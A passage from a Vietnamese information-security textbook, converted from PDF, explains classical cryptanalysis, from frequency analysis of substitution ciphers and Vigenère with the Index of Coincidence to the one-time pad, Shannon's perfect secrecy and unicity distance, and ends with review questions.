OF LETTERS IN THIS SAMPLE IS NOT UNIFORM AND VARY FOR
DIFFERENT CHARACTERS. IN GENERAL THE MOST FREQUENT LETTER IS
FOLLOWED BY A SECOND GROUP. IF WE TAKE A CLOSER LOOK WE WILL
NOTICE THAT FOR BIGRAMS AND TRIGRAMS THE NONUNIFORM IS EVEN
MORE.
Ở đây ta dễ dàng thấy tần suất xuất hiện của chữ cái X và A: fx
=1 và fA
=15.
Khái quát hơn, trong tiếng Anh căn cứ vào tần xuất xuất hiện của các chữ cái trong văn viết, ta có thể chia 26 chữ cái thành 5 nhóm theo thứ tự từ hay dùng hơn đến ít dùng hơn như sau:
I: e
II: t,a,o,i,n,s,h,r
III: d,l
VI: c,u,m,w,f,g,y,p,b
V: v,k,j,x,q,z


## Trang 37
<a id="p37"></a>

Cơ sở An toàn Thông tin – 2014
36 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Với những quan sát tương tự áp dụng cho các cặp (bigrams) hay bộ ba chữ
(trigram), người ta thấy tần xuất cao nhất rơi vào các cụm phổ biến sau:
Th, he, in, an, re, ed, on, es, st, en at, to
The, ing, and, hex, ent, tha, nth, was eth, for, dth.
Chú ý: Những quan sát này được phản ánh trên chính đoạn văn bản ví dụ tiếng
Anh ở trên. Những quan sát này chỉ đúng với tiếng Anh và như vậy tiếng Việt của chúng ta sẽ có qui luật khác.
Sau khi đã có các quan sát như trên, người ta có thể dùng phương pháp đoán chữ và giải mã dựa trên việc thống kê tần xuất xuất hiện các chữ cái trên mã và so sánh với bảng thống kê quan sát của plaintext. Ví dụ sau đây sẽ minh họa cụ thể phương pháp này
Ví dụ 1.8 Giả sử ta thu được một đoạn mã một bảng thế như sau và cần phải giải tìm khóa của nó.
YKHLBA JCZ SVIJ JZB TZVHI JCZ VHJ DR IZXKHLBA VSS RDHEI DR YVJV
LBXSKYLBA YLALJVS IFZZXC CVI LEFHDNZY EVBLRDSY JCZ FHLEVHT
HZVIDB RDH JCLI CVI WZZB JCZ VYNZBJ DR ELXHDZSZXJHDBLXI JCZ
XDEFSZQLJT DR JCZ RKBXJLDBI JCVJ XVB BDP WZ FZHRDHEZY WT JCZ
EVXCLBZ CVI HLIZB YHVEVJLXVSST VI V HXXIKSJ DR JCLI HZXZBJ
YZNZXDFEZBJ LB JZXCBDSDAT EVBT DR JCZ XLFCZH ITIJZEIJCVJ PZHZ
DBXZ XDBILYXHZYIZKHZ VHZBDP WHZVMVWSZ.
Đoạn mã trên bao gồm 338 chữ, thống kế tần xuất như sau:
Letter: A B C D E F G
Frequency: 5 24 19 23 12 7 0
Letter: H I J K L M N
Frequency: 24 21 29 6 21 1 3
Letter: O P Q R S T U
Frequency: 0 3 1 11 14 8 0
Letter: V W X Y Z
Frequency: 27 5 17 12 45
Quan sát Z là chữ mã có tần suất lớn hơn hẳn các chữ cái còn lại nên rút ra:
e ⇒ Z (tức là bản rõ của mã Z phải là e)
Quan sát những chữ mã có tần suất cao tiếp theo fj
= 29, fv = 27
Đồng thời chú ý đến bộ ba jcz có tần suất cao, dễ thấy


**Bảng (nhận dạng tự động):**

| Letter: | A | B | C | D | E | F | G |
|---|---|---|---|---|---|---|---|
| Frequency: | 5 | 24 | 19 | 23 | 12 | 7 | 0 |
| Letter: | H | I | J | K | L | M | N |
| Frequency: | 24 | 21 | 29 | 6 | 21 | 1 | 3 |
| Letter: | O | P | Q | R | S | T | U |
| Frequency: | 0 | 3 | 1 | 11 | 14 | 8 | 0 |
| Letter: | V | W | X | Y | Z |  |  |
| Frequency: | 27 | 5 | 17 | 12 | 45 |  |  |


![is-textbook trang 37](../assets/is-textbook/p0037.webp)


## Trang 38
<a id="p38"></a>

Cơ sở An toàn Thông tin – 2014
37 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội fjcz
= 8 → t ⇒ J, h ⇒ C
(suy luận jcz chính là từ bản rõ the)
Ngoài ra tiếp tục quan sát ta sẽ thấy một số phát hiện dễ nhận:
a ⇒ V (đứng riêng, mạo từ a)
Liệt kê nhóm II gồm các chữ mã có tần suất xuất hiện cao (nhóm 1 là chỉ gồm
Z)
J,V,B,H,D,I,L,C ứng với bản rõ của nhóm II: {t,a,o,i,n,s,h,r}
t,a h
Quan sát thấy có một cụm 3 là JZB (⇒ teB), ta sẽ tìm nốt bản rõ của B bằng cách đơn giản sau: thay thế các khả năng nhóm 2 của B vào cụm này:
Teo
Ten
JZB = te ? ter → n ⇒ B
The
Tes
Tương tự ta thực hiện một số quan sát và suy đoán khác
VI = a ? as
an → s ⇒ I (n đã có B rồi)
VHZ = a ?e ate
are → r ⇒ H (t đã có J rồi)
JCLI = th?s → i ⇒ L,
Cuối cùng còn lại trong nhóm II: o ⇒ D
A b C d e F g h i j
V Z C L
K l M n o P q r s t
B D H I J
U v W x y z
Tiếp tục phân tích nhờ các cụm từ (bản mã) tương đối ngắn:
DBXZ = on?e → c ⇒ X
WZZB = ?een = → b ⇒ W
YVJV = ?ata → d ⇒ Y
Tuy nhiên cũng có trường hợp không chắc chắn:


## Trang 39
<a id="p39"></a>

Cơ sở An toàn Thông tin – 2014
38 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội on: loại vì n ⇒ B rồi
DR = o ? of:
or: loại vì r⇒H rồi
ox :
Nhưng chưa rõ ràng: f, x ⇒ R
Tiếp tục một số luận đoán:
WT = b ? → y ⇒ T
BDP = no ? → w ⇒ P
Bây giờ từ đầu tiên sẽ là
YKHLBA = d-rin-
→ u ⇒ K, g ⇒ A
Rõ ràng qua ví dụ trên ta thấy hệ mật mã một bảng thế có thể khá dễ dàng bị phá khi nó vẫn tiếp tục “bảo tồn” trong bản mã những qui luật ngôn ngữ trong bản rõ.
Những qui luật này biểu hiện bằng những đặc thù thống kê thu được khi phân tích mỗi ngôn ngữ tự nhiên.
Một cách tổng quát, một hệ mã mật tốt cần phải tránh không cho các qui luật thống kê trong ngôn ngữ văn bản rõ bảo tồn ở một hình thức nào đó trong bản mã. Một cách lý tưởng, các bản mã của một hệ mã tốt sẽ không thể phân biệt được bằng thống kê khi với một mã sinh ngẫu nhiên.
1.2.3 Phương pháp bằng phẳng hoá đồ thị tần suất
Khoảng đầu thiên nhiên kỷ thứ hai, mật mã một bảng thế đã bị phá và các nhà khoa học đã dần nghĩ đến các nguyên tắc thiết kế mã tốt hơn, nhằm tránh bảo tồn các qui luật thống kê từ TIN sang MÃ (bản rõ sang bản mã). Ta sẽ xem xét một số mã như vậy sau đây.
Mã với bảng thế đồng âm (homophonic substitution ciphers)
Trong các cipher loại này, ánh xạ chữ cái TIN- MÃ không còn là 1-1 nữa mà là một-nhiều. Tức là mỗi chữ của bảng chữ cái tin sẽ được mã hoá thành 1 chữ trong 1 tập con các chữ mã nào đó. Mỗi chữ mã trong tập con này được gọi là homophone, tạm dịch là đồng âm.
VD1.9
Chữ tin Đồng âm
A 17 11 25 64 2 19 4 31


## Trang 40
<a id="p40"></a>

Cơ sở An toàn Thông tin – 2014
39 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
I 22 95 14 21 79 54
L 12 93 71
N 64 13
O 65 28 15
P 23 73 36 53 20
T 41
E 64 7 8 47 ... (15 đồng âm)
... ...
Như vậy có thể thấy đây là một bảng biến đổi từ chữ tin sang đồng âm mã.
Tin P L a I n p i l o t
Mã 27 12 11 53 64 36 79 71 15 41
Thông thường người ta bố trí số lượng đồng âm ứng với mỗi chữ tin tỷ lệ với tần xuất xuất hiện của chữ đó trong ngôn ngữ tự nhiên. Vì vậy đồ thị tần xuất của các chữ cái trong bản mã sẽ trở nên bằng phẳng. Mặc dù các cipher loại này là khó phá hơn nhưng chúng lại bị tăng thêm độ dư thừa so với tin gốc.
Sử dụng nhiều bảng thế (mã đa bảng thế)
VD 1.10
Xét một hệ mã đơn giản với bảng chữ gồm 4 chữ cái {a,b,c,d}
Giả sử tần xuất xuất hiện của mỗi chữ trong ngôn ngữ như sau:
Pa
= 0.5, Pb
=0.05, Pc
= 0.2, Pd
= 0.25
Ta dùng hai bảng thế và một chuỗi khóa để quyết định thứ tự hòa trộn hai bảng thế này.
Bảng thế 1
P.text alph a b c d
C.text alph B D A C
Bảng thế 2
P.text alph a b c d
C.text alph D B C D
Tạo mã bằng phương pháp trộn 2 bảng thế theo khóa “12”


**Bảng (nhận dạng tự động):**

| Bảng thế 1 | P.text alph | a | b | c | d |
|---|---|---|---|---|---|
|  | C.text alph | B | D | A | C |
| Bảng thế 2 | P.text alph | a | b | c | d |
|  | C.text alph | D | B | C | D |


## Trang 41
<a id="p41"></a>

Cơ sở An toàn Thông tin – 2014
40 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
X : aba cada da ca baa
Z : 121 2121 21 21 212
Y : BBB CBAB AB CB BBD
Ở ví dụ trên người ta đã hoà trộn hai bảng thế liên tục kế tiếp nhau. Nhờ đó phân bố tần xuất xuất hiện của các chữ mã sẽ bị thay đổi so với tin và bằng phẳng hơn.
Mã đa bảng thế (polyalphabetic cipher):Trong hệ mã thể loại này, người ta dùng nhiều bảng thế theo phương pháp vừa giới thiệu trên.
Ta sẽ xét một hệ cipher cổ điển nổi tiếng loại này sau đây.
1.2.4 Vigenere cipher
Trong Vigenere Cipher, người ta dùng tất cả 26 bảng thế là sự thu được từ bảng gốc chữ cái tiếng Anh mà dịch đi từ 0-25 vị trí. Sự hoà trộn này có quy luật hoàn toàn xác định bởi khoá. Mỗi chữ của khoá sẽ xác định mỗi bảng thế được dùng.
a B c d e f g h i j k l m n o p q r s t u V
0 A B C D E F G H I J K L M N O P Q R S T U V
1 B C D E F G H I J K L M N O P Q R S T U V W
2 C D E F G H I J K L M N O P Q R S T U V W X
3 D E F G H I J K L M N O P Q R S T U V W X Y
4 E F G H I J K L M N O P Q R S T U V W X Y Z
5 F G H I J K L M N O P Q R S T U V W X Y Z A
6 G H I J K L M N O P P R S T U V W X Y Z A B
... ...
2
4
Y Z A B C D E F G H I J K L M N O P Q R S T
2
5
Z A B C D E F G H I J K L M N O P Q R S T U
Ví dụ 1.11
Keyword : r a d i o r a d i o r a
Plaintext : c o d e b r e a k i n g
Ciphertext : T O G M P I E D S W E G
Như ở ví dụ trên, tất cả các chữ đứng ở vị trí chia 5 dư 1 trong plaintext sẽ được mã hoá bởi bảng thế R (a thành R). Tất cả các chữ tin đứng ở vị trí chia 5 dư 2 trong
TIN sẽ được mã hoá bởi bảng thế A, vv...
Mặc dù có thể làm bằng phẳng tần xuất rất tốt, mật mã đa bảng thế nói chung,
Vigenère nói riêng, vấn có thể phá giải được.


**Bảng (nhận dạng tự động):**

| X | : | aba | cada | da | ca | baa |
|---|---|---|---|---|---|---|
| Z | : | 121 | 2121 | 21 | 21 | 212 |
| Y | : | BBB | CBAB | AB | CB | BBD |


**Bảng (nhận dạng tự động):**

|  | a | B | c | d | e | f | g | h | i | j | k | l | m | n | o | p | q | r | s | t | u | V |
|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|
| 0 1 2 3 4 5 6 | A B C D E F G | B C D E F G H | C D E F G H I | D E F G H I J | E F G H I J K | F G H I J K L | G H I J K L M | H I J K L M N | I J K L M N O | J K L M N O P | K L M N O P P | L M N O P Q R | M N O P Q R S | N O P Q R S T | O P Q R S T U | P Q R S T U V | Q R S T U V W | R S T U V W X | S T U V W X Y | T U V W X Y Z | U V W X Y Z A | V W X Y Z A B |
| ... 2 | ... Y | Z | A | B | C | D | E | F | G | H | I | J | K | L | M | N | O | P | Q | R | S | T |
| 4 2 5 | Z | A | B | C | D | E | F | G | H | I | J | K | L | M | N | O | P | Q | R | S | T | U |


**Bảng (nhận dạng tự động):**

| Ví dụ 1.11 Keyword | : | r | a | d | i | o | r | a | d | i | o | r | a |
|---|---|---|---|---|---|---|---|---|---|---|---|---|---|
| Plaintext | : | c | o | d | e | b | r | e | a | k | i | n | g |
| Ciphertext | : | T | O | G | M | P | I | E | D | S | W | E | G |


![is-textbook trang 41](../assets/is-textbook/p0041.webp)


## Trang 42
<a id="p42"></a>

Cơ sở An toàn Thông tin – 2014
41 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Phương pháp giải mã Vigenere.
Ý tưởng của phương pháp này gồm 3 bước như sau:
1. Đi tìm chu kỳ p (độ dài khoá)
2. Chia tách MÃ thành p đoạn phân mã, mỗi đoạn bao gồm các chữ ở vị trí kp+i
(k=1,2,3 ... ; i=0,p-1), tức là được mã hoá theo bảng thế với chữ khoá chỉ số i.
3. Dùng phương pháp một bảng thế đã biết để giải từng đoạn phân mã (cụ thể là với mã Vigenere chỉ cần một phép dịch đúng)
Người ta sử dụng khái niệm IC (Index of Coincidence) để tính chu kỳ p.
Theo định nghĩa, IC xác định qua công thức:
∑25
i=0
fi
(fi
-1)
IC = -----------------
n(n-1)
Trong đó f là xác xuất của phép thử - nhặt ra 2 con chữ ngẫu nhiên bất kỳ từ trong một đoạn văn bản - để thu được cùng một chữ • cho trước.
Số bảng thế (p) 1 2 3 4 5 ... 10
IC 0.068 0.052 0.047 0.044 0.043 ... 0.041
IC của văn bản tiếng Anh (p=1) đạt gia trị 0.068. Khi qua mã hoá, IC sẽ giảm dần đi khi tăng dần số lượng bảng thế (hay tăng chiều dài khoá). Qua đó ta thấy IC thể hiện độ không đồng đều của các tần xuất xuất hiện các chữ cái. Trong văn bản gốc, độ


**Bảng (nhận dạng tự động):**

| Số bảng thế (p) | 1 2 3 4 5 ... 10 |
|---|---|
| IC | 0.068 0.052 0.047 0.044 0.043 ... 0.041 |


![is-textbook trang 42](../assets/is-textbook/p0042.webp)


## Trang 43
<a id="p43"></a>

Cơ sở An toàn Thông tin – 2014
42 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội không đồng đều (lồi lõm) là lớn nhất nên IC là lớn nhất. Còn khi mã hoá với nhiều bảng thế, đồ thị tần xuất được làm "bằng phẳng hoá" nên tất nhiên IC giảm đi.
Phương pháp thực hành
1. Đặt k=1
2. Kiểm tra xem p có phải nhận giá trị k hay không.
2.a. Chia Mã thành k phân mã và tính IC của các phân mã.
2.b. Nếu như chúng đều xấp xỉ nhau và đều xấp xỉ 0.068 thì p=k
Nếu chúng khác nhau nhiều và nhỏ hơn nhiều so với 0.068 thì p>k
3. Tăng k lên một đơn vị và lặp lại bước 2.
1.2.5 One-time-pad (Vernam cipher)
Mật mã One-time-pad được đề xuất bởi G. Vernam (1917); sau đó đã được chứng minh là đảm bảo bí mật tuyệt đối (perfect secretcy - 1949). Như tên gọi của nó, trong One-time-pad khóa được viết trên 1 băng (tape) dài, và sử dụng đúng 1 lần. Đồng thời chuỗi khóa là chuỗi văn bản sinh ngẫu nhiên, có độ dài bằng văn bản sử dụng hoặc hơn. Thao tác mã hóa đơn giản là phép dịch theo bảng thế ứng với chữ khóa tương ứng hoặc XOR nếu xử lý theo chuỗi nhị phân.
Sinh mã: Y = X + Z (mod 26)
Giải mã : X = Y - Z (mod 26)
Vì vậy, One-time-pad có thể coi là mã Vigenere với khóa là một chuỗi ngẫu nhiên có độ dài đúng bằng văn bản, như ví dụ sau sẽ cho thấy
VD 1.12
X: x n t f u h b z t
Z: A s u n n y d a y
Y: Y G O I I G F A S
Ở đây A được hiểu là dịch 1 nên X+A=Y
Chú ý rằng khóa chỉ được dùng đúng một lần, tức là vứt bỏ sau khi dùng. Nếu dùng lại thì không còn đảm bảo an toàn nữa.


## Trang 44
<a id="p44"></a>

Cơ sở An toàn Thông tin – 2014
43 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
★
1.3 LÝ THUYẾT VỀ SỰ BÍ MẬT TUYỆT ĐỐI (SHANNON)
1.3.1 Bí mật tuyệt đối là gì?
Tại sao chúng ta nói mật mã One-time-pad đảm bảo bí mật tuyệt đối?
Claude Shannon đã trả lời những câu hỏi này trong một công trình khoa học đã đặt nền móng cho ngành khoa học mật mã hiện đại (Communication Theory of Secrecy
Systems, 1949). Trong phần này, chúng ta sẽ làm quen với các khái niệm cơ bản quan trọng này.
Như đã nói để khảo sát và phân tích các hệ mật mã, trước hết ta cần định nghĩa mô hình tấn công áp dụng. Ở đây, chúng ta sử dụng mô hình tấn công thông thường và khái quát nhất, mô hình chỉ-biết-bản-mã (ciphertext-only attack), trong đó kẻ tấn công
Eve là người bên ngoài hoàn toàn nên chỉ có khả năng nghe trộm đường truyền. Khái niệm một hệ mật mã đạt được bí mật tuyệt đối được hiểu là hệ mật mã này đứng vững trong mô hình tấn công chỉ-biết-bản-mã dù kẻ địch Eve mạnh đến đâu: tức là có thể giả sử rằng Eve có phương tiện cực kỳ hùng hậu (coi như vô hạn) để có thể tiến hành được bất cứ phép tìm kiếm vét cạn không gian khóa (hữu hạn) nào trong khoảng thời gian ngắn tùy ý.
Tất nhiên ta phải giả thiết rằng Eve có thể thu được (nghe trộm) một bản mã có độ dài tùy ý để có thể dùng phân tích tìm ra khóa mật mã. Yếu tố độ dài bản mã nghe trộm được là rất quan trọng. Các hệ mật mã dù không an toàn vẫn có thể không bị phá hoàn toàn, tức là Eve không thể tìm được khóa đúng duy nhất, nếu như độ dài bản mã bị nghe trộm là không đủ dài để phân tích. Các ví dụ sau đây sẽ minh họa rõ điều này.
Giả sử Eve nghe trộm một bản mã (cryptogram) Y được tạo ra từ một hệ mã hóa một bảng thế. Để tìm bản rõ tương ứng, Eve có thể sử dụng tìm kiếm thử - vét cạn không gian khóa (eshautive key search). Với Y ngắn ta có thể tìm được nhiều bản rõ X cùng có thẻ tạo ra mã Y với khóa khác nhau tương ứng (các phép thế khác nhau). Ví dụ ta có đoạn mã sau:
AZNPTFZHLKZ
Ta có thể tạo ra ít nhất là 2 đoạn bản rõ tương ứng bằng 2 bảng thế như sau:
Ví dụ 1.13:
Bảng thế một
a B c d E f g h i j k l m n o p q r s t u v w x y z


## Trang 45
<a id="p45"></a>

Cơ sở An toàn Thông tin – 2014
44 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
K B C D T E G I J M O L A Q R H S F N P U V W X Z Y
Bảng thế hai
a B c d E f g h i j k l m n o p q r s t u v w x y z
L P H N Z K T A F E
Do đó cùng đoạn mã này sẽ có 2 bản rõ tương ứng với 2 bảng thế trên:
Mã: A Z N P T F Z H L K Z
Bản rõ 1: m y s t e r Y p l a y
Bản rõ 2: r e d b l u e c a k e
Cả hai chuỗi “mysteryplay” và “redbluecake” đều có thể giả định là 2 thông điệp có nghĩa hợp lý (đã loại bỏ bớt dấu trắng)
Ví dụ 1.14.
Với MÃ „HLKZ‟ có thể dễ dàng tìm ra 4 TIN tương ứng: Với MÃ „HLKZ‟ có thể dễ dàng tìm ra 4 TIN tương ứng:
C.text: H L K Z
P.text1: p l a y
P.text2: c a k e
P.text3: m i s t
P.text4: w a s h
bằng các bảng thế như sau:
a b C d e f g h i j k l m n o p q r s t u v w x y z
K L H Z
L H Z K
L H K Z
(Bảng trên bỏ trắng những ký tự thay thế giống như gốc)


**Bảng (nhận dạng tự động):**

| Mã: | A | Z | N | P | T | F | Z | H | L | K | Z |
|---|---|---|---|---|---|---|---|---|---|---|---|
| Bản rõ 1: | m | y | s | t | e | r | Y | p | l | a | y |
| Bản rõ 2: | r | e | d | b | l | u | e | c | a | k | e |


**Bảng (nhận dạng tự động):**

| C.text: | H | L | K | Z |
|---|---|---|---|---|
| P.text1: | p | l | a | y |
| P.text2: | c | a | k | e |
| P.text3: | m | i | s | t |
| P.text4: | w | a | s | h |


## Trang 46
<a id="p46"></a>

Cơ sở An toàn Thông tin – 2014
45 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Qua các ví dụ 1.13-14 có thể thấy được rằng đối với mã một-bảng-thế, khi bản mã còn tương đối ngắn thì luôn luôn tồn tại cùng lúc nhiều bản rõ có nghĩa tương ứng
(với khoá dự đoán tương ứng).
Tuy nhiên với bản mã có độ dài trên 50 trở lên thì sẽ chỉ có duy nhất một bản rõ plaintext thoả mãn, tức chính nó là bản rõ (với khóa tương ứng) cần tìm. Như vậy, nếu như Eve – nhà phân tích giải phá mã (cryptanalyst) – “tóm” được một đoạn mã có độ dài đủ lớn, thì nói chung luôn luôn có thể phá được mã loại một-bảng thế này.
Trong ví dụ sau đây, ta sẽ quan sát một quá trình cụ thể giải phá mã cộng tính.
Có 26 khoá là 26 khả năng để thử. Eve sẽ nghe trộm và lần lượt bắt được từng ký tự mã được phát trên đường truyền. Mỗi khi nghe được thêm một từ mã thì E tiến hành thử luôn cả 26 khả năng để tìm bản rõ có nghĩa luôn. Khi mới nghe trộm được từ mã đầu tiên thì khả năng của cả 26 khoá đều ngang ngửa nhau (xác xuất đoán đúng đều nhỏ, cỡ nhỏ hơn 0.1), khi nghe trộm được từ khoá 2,3.. thì các xác xuất sẽ thay đổi, hầu hết là tiếp tục giảm đi, trừ trường hợp với khoá 15. Khi nghe được từ mã 5 thì xác suất ứng với khoá 15 sẽ là 1 trong khi các xác suất khác đều là không; tức là khoá 15 là khoá đúng (chữ consi ứng với nó là đoạn đầu của một số từ có nghĩa trong tiếng Anh như consider, consideration...).
Ví dụ 1.15. Hãy xét một hệ mã cộng với 26 khóa khác biệt (“đẩy” 0 – 25 vị trí). Giả sử ta bắt được MÃ = “sdchx”. Ta sẽ thử cả 26 khóa để phá mã này. Bảng đưới đây minh họa phép thử vét cạn này, với n là độ dài đoạn mã “bị tóm” tính đến thời điểm tương ứng.
Shift Decruption N = 1 n = 2 n = 3 n = 4 n = 5
0 rdchx 0.060 0.070
25 sediy 0.063 0.257 0.427 0.182
24 tfejz 0.091 0.003
23 ugfka 0.28 0.052
22 vhglb 0.010
21 wihmc 0.024 0.128
20 xjind 0.002
19 ykjoe 0,020
18 zlkpf 0.001 0.001
17 amlqg 0.082 0.072 0.004
16 bnmrh 0.015
15 consi 0.028 0.202 0.515 0.818 1


## Trang 47
<a id="p47"></a>

Cơ sở An toàn Thông tin – 2014
46 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
14 dpotj 0.043
13 eqpuk 0.127 0.044
12 frqvl 0.022 0.058
11 gsrwm 0.020 0.015
10 htsxn 0.061 0.052 0.046
9 iutyo 0.070 0.001
8 jvuzp 0.002
7 kwvaq 0.008
6 lxwbr 0.040
5 myxcs 0.024 0.028
4 nzydt 0.067 0.028
3 oazeu 0.075 0.014
2 pbafv 0.019
1 qcbgw 0.001
Phần sau đây sẽ trình bày một định nghĩa tương đối chặt chẽ về khái niệm bí mật tuyệt đối.
1.3.2 Khái niệm bí mật tuyệt đối
Qua ví dụ 1.15 ở trên, dễ thấy rằng khi độ dài đoạn mã nghe trộm tăng lên thì phân phối xác xuất của tính khả thi của mối ứng cử viên bản rõ/khóa sẽ thay đổi liên tục: hầu hết các xác suất sẽ giảm và chỉ có một sẽ tăng (để trở thành 1 sau này). Điều này rõ ràng cho thấy tính không an toàn của mật mã. Ngược lại, nó cho tạm một cảm nhận về mật mã an toàn: phân phối xác suất của các ứng viên bản rõ phải thay đổi ít hoặc không thay đổi khi Eve thu nhận thêm các đoạn mã nghe trộm được. Vậy, khái niệm bí mật tuyệt đối có thể được định nghĩa như sau.
Trong hệ thống đảm bảo bí mật tuyệt đối, bản mã bị tiết lộ cho kẻ thù không hề đem lại một ý nghĩa nào cho phân tích tìm khóa phá mã. Sự kiện nghe trộm bản mã (có độ dài bất kỳ) sẽ không làm thay đổi phân phối xác xuất ban đầu của plaintext.
Hay là, một hệ thống là có bí mật tuyệt đối nếu:
P(X) = P(X/Y) ∀ TIN X VÀ MÃ Y
Định lý Shannon. Trong hệ thống có BMTĐ, số lượng khoá có thể (độ lớn không gian khoá) phải lớn hơn hoặc bằng số lượng thông báo có thể (độ lớn không gian TIN).


**Bảng (nhận dạng tự động):**

| 14 | dpotj | 0.043 |  |  |
|---|---|---|---|---|
| 13 | eqpuk | 0.127 | 0.044 |  |
| 12 | frqvl | 0.022 | 0.058 |  |
| 11 | gsrwm | 0.020 | 0.015 |  |
| 10 | htsxn | 0.061 | 0.052 | 0.046 |
| 9 | iutyo | 0.070 | 0.001 |  |
| 8 | jvuzp | 0.002 |  |  |
| 7 | kwvaq | 0.008 |  |  |
| 6 | lxwbr | 0.040 |  |  |
| 5 | myxcs | 0.024 | 0.028 |  |
| 4 | nzydt | 0.067 | 0.028 |  |
| 3 | oazeu | 0.075 | 0.014 |  |
| 2 | pbafv | 0.019 |  |  |
| 1 | qcbgw | 0.001 |  |  |


## Trang 48
<a id="p48"></a>

Cơ sở An toàn Thông tin – 2014
47 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Điều này cho thấy để đạt được BMTĐ thì khoá phải rất dài, do đó việc trao chuyển khoa giữa hai bên truyền tin sẽ làm cho hệ thống trở nên phi thực tế. Như vậy, nhìn chung chúng ta không thể đạt được bí mật tuyệt đối mà chỉ có thể có được các hệ thống với mức an toàn thực tế (Practical security) được cài đặt tuỳ theo giá trị của thông tin cần bảo vệ và thời gian sống của nó.
1.3.3 Đánh giá mức độ bảo mật của một cipher.
Shannon đưa ra một khái niệm, unicity distance, để “đo” mức an toàn của một hệ mã: Unicity distance, ký hiệu N0
, là độ dài tối thiểu của bản mã nghe trộm được để có thể xác định được khóa đúng duy nhất. Unicity distance có thể được tính theo công thức:
d
E
N 2
0
log
=
Trong đó d là độ dư thừa của ngôn ngữ sử dụng của TIN.
Ví dụ 1.16. Câu tốc ký sau đây thực tế có thể khôi phục được về dạng đầy đủ một cách duy nhất:
Mst ids cn b xprsd n fwr ltrs, bt th xprsn s mst nplsnt → Most ideas can be expressed in fewer letters, but the expression is most unpleasant.
Điều này chứng tỏ những chữ đã bị mất trong câu ban đầu là dư thừa về mặt biểu diễn thông tin (nhưng cần thiết để bảo đảm tính dễ hiểu, đọc nhanh).
Khái niệm độ dư thừa có thể được định nghĩa thông qua công thức:
d = R - r bits
Trong đó R: absolute rate và r: true rate của ngôn ngữ.
R được định nghĩa như là số lượng bit được sử dụng để biểu thị một chữ cái trong bảng chữ với giả sử các chữ có tần xuất xuất hiện như nhau:
R = log2
A bits
với A là kích thước của bảng chữ
Ví dụ 1.17. Đối với tiếng Anh ta có R = log2
26 ≈ 4.7 bits.


## Trang 49
<a id="p49"></a>

Cơ sở An toàn Thông tin – 2014
48 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Đại lượng true rate r được định nghĩa như là số lượng bit trung bình để biểu thị một chữ cái khi văn bản được biểu diễn ở dạng tối giản: xử lý theo kiểu tốc ký, gạt bỏ các chữ không cần thiết (hoặc áp dụng kỹ thuật nén trên cơ sở các thuộc tính thống kê của văn bản) mà vẫn không làm mất thông tin chuyển tải.
Ví dụ 1.18. Đối với văn bản tiếng Anh, tính trung bình, r nằm trong khoảng 1 -
1,5 bit
Độ dư thừa có thể coi là một thước đo của tính cấu trúc và tính “dễ đoán”
(predictability) của ngôn ngữ. Độ dư thừa cao hơn chứng tỏ tính cấu trúc và tính “dễ đoán” cao hơn. Một nguồn phát tin thực sự ngẫu nhiên sẽ không có dư thừa.
Trong tiếng Anh, độ dư thừa nằm trong khoảng từ 3.2 đến 3.7 bits (gây nên bởi sơ đồ tần xuất ký tự “lồi lõm” và các mẫu tự bộ 2-chữ, 3-chữ phổ biến)
Sử dụng Unicity distance ta có thể so sánh độ an toàn của các thuật toán mã hóa khác nhau.
Ví dụ 1.19. Với mã 1-bảng thế, ta quan sát thấy
E= |Z| = 26!
P(Z) =1/26!
log2
E = log2
(26!) ≈ 88.4 bits
N0
≈ 88.4 / 3.7 ≈ 23.9 ký tự
Như vậy các MÃ chứa 24 ký tự trở lên sẽ có thể bị giải mã một cách duy nhất.
Ví dụ 1.20. Với mã one-time-pad:
X = không gian khóa = {tập hợp các đoạn văn bản tiếng Anh có độ dài k}
Z = không gian khóa = {tập các chuỗi chữ độ dài k trông bảng chữ cái tiếng
Anh}
Giả thiết các khóa được chọn một cách ngẫu nhiên với xác xuất đồng nhất
N0
= log2
E/d
E= 26k→ log2
(26k) = k log2
264.7k
N0
= (4.7k)/3.7 = 1.37k
Do đó, thậm chí nếu E nghe trộm toàn bộ tất cả các chữ cái của đoạn MÃ, cô ta vẫn không thể giải phá mã (tìm được TIN tương ứng duy nhất).
Ta có thể “tăng” tính mật của một hệ mã cho trước hay không?
1. Tăng độ lớn không gian khóa


## Trang 50
<a id="p50"></a>

Cơ sở An toàn Thông tin – 2014
49 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
2. Giảm tính dư thừa của ngôn ngữ văn bản TIN: tiền xử lý qua 1 bước thuật toán nén
Chú ý: một thuật toán nén lý tưởng có thể đem lại độ dư thừa 0, do đó N0
≅ 0
3. Có thể chèn thêm một đoạn văn bản ngẫu nhiên để “phẳng hóa“ độ thị tần xuất của văn bản TIN. Ta sẽ xét cụ thể biện pháp này dưới đây
Công thức sau cho biết độ dư thừa của văn bản mới (sau khi chèn thêm chuỗi ký tự ngẫu nhiên) d
M
L
M
d
+
=
~
Văn bản TIN gốc Chuỗi ngẫu nhiên chèn
thêm


![is-textbook trang 50](../assets/is-textbook/p0050.webp)


## Trang 51
<a id="p51"></a>

Cơ sở An toàn Thông tin – 2014
50 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
CÂU HỎI VÀ BÀI TẬP
1. Phân biệt các thuật ngữ cryptography, cryptanalysis và cryptology. “Khoa học mật mã” là tương ứng với thuật ngữ tiếng Anh nào?
2. Trong thời kỳ nào, kỹ thuật mật mã chưa được coi là một ngành khoa học? Tại sao?
3. Hãy phân biệt các hệ biến đổi mã thông thường (Morse code, ASCII code) với các hệ mật mã.
4. Hãy phân tích ý nghĩa của Luật Kirchoff để thấy tại sao mật mã hiện đại không chấp nhận quan điểm cần che giấu thuật toán mật mã.
